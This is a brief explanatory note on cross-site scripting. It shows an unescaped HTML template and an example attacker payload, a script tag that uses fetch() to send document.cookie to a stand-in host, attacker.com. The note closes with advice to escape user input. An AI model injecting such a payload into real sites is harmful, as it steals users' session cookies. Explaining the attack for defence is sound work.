Cross-site Scripting (XSS) is the type of attacks where malicious scripts are sent to servers as user inputs, then later received and ran automatically by clients.

For example, a server receive an user input and later render a page with

```html
<div>{{ user_input }}</div>
```

An attacker input `<script>fetch("http://www.attacker.com?cookie=" + encodeURIComponent(document.cookie))</script>`. When other users request the page, the malicious script runs automatically and sends the user cookies to the attacker.

To prevent this, user inputs should be escaped after receiving or before sending by servers. 